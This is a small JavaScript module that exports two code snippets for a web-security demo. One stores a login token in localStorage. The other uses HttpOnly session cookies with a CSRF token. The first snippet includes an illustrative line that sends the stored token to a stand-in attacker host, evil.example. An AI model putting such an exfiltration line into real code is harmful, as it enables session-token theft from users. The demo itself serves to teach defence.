// The key lines shown under the demo. Lines starting with "!" are highlighted.
export const TRAP_CODE = `
const { token } = await api.post('/login', credentials);
!localStorage.setItem('token', token);            // any script on the page can read this

fetch('/api/orders', {
!  headers: { Authorization: \`Bearer \${localStorage.getItem('token')}\` },
});

// One line of injected script is enough:
!fetch('https://evil.example', { method: 'POST', body: localStorage.getItem('token') });
`;

export const PATTERN_CODE = `
// Server, on login: the session never reaches JavaScript
!Set-Cookie: session=…; HttpOnly; Secure; SameSite=Lax; Path=/
Set-Cookie: csrf=…; Secure; SameSite=Lax; Path=/     // readable on purpose

// Reads: the browser attaches the cookie
!fetch('/api/orders', { credentials: 'include' });

// Writes: echo the CSRF token, which another site can't read
fetch('/api/address', {
  method: 'POST', credentials: 'include',
!  headers: { 'X-CSRF-Token': readCookie('csrf') },
});
`;
